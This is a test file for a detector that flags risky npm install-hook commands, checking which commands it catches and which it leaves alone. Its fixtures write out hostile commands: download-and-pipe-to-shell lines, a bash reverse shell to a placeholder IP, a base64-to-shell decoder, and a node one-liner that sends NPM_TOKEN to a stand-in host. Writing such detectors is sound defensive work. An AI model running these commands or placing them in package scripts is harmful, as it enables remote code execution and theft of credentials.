import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { riskyScripts } from '../../src/registry/scripts.ts';

const why = (command: string) => riskyScripts({ postinstall: command })[0]?.why;

describe('riskyScripts', () => {
  it('flags what runs or installs a package outside the lockfile', () => {
    for (const c of ['npx -y some-tool', 'pnpm dlx some-tool', 'yarn dlx some-tool', 'bunx some-tool', 'npm exec -- some-tool', 'cd x && bun x some-tool']) {
      assert.equal(why(c), 'runs a package that is not in the lockfile', c);
    }
    for (const c of ['npm install some-lib', 'npm i --no-save @a/b', 'yarn add x']) assert.equal(why(c), 'installs packages that are not in the lockfile', c);
    for (const c of ['npx only-allow pnpm', 'npx --no-install husky', 'npx node-gyp rebuild', 'npm run build', 'npm install', 'npm install --production', 'node npx.js']) {
      assert.equal(why(c), undefined, c);
    }
  });

  it('flags commands that fetch and run something, or decode a payload', () => {
    assert.equal(why('curl -sSL https://x.example/i.sh | sh'), 'pipes a download into a shell');
    assert.equal(why('wget -qO- http://1.2.3.4/x | sudo bash'), 'pipes a download into a shell');
    assert.equal(why('curl https://x.example/a -o /tmp/a && chmod +x /tmp/a && /tmp/a'), 'downloads a file');
    assert.equal(why('powershell -enc SQBFAFgA'), 'runs PowerShell');
    assert.equal(why('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'), 'opens a raw TCP connection');
    assert.equal(why('echo aGk= | base64 -d | sh'), 'decodes an encoded payload');
    assert.equal(
      why(`node -e "require('https').get('https://x.example/'+process.env.NPM_TOKEN)"`),
      'runs inline code that reaches out',
    );
  });

  it('leaves ordinary install commands alone', () => {
    for (const command of [
      'node-gyp rebuild',
      'node install.js',
      'prebuild-install || node-gyp rebuild',
      'node scripts/postinstall.js',
      'opencollective-postinstall || exit 0',
      `node -e "try{require('./postinstall')}catch(e){}"`,
      'patch-package',
      'node ./download-binary.js',
    ]) {
      assert.equal(why(command), undefined, command);
    }
  });

  it('reports each risky hook', () => {
    assert.deepEqual(
      riskyScripts({ preinstall: 'node check.js', postinstall: 'curl x | sh' }).map((r) => r.hook),
      ['postinstall'],
    );
  });
});
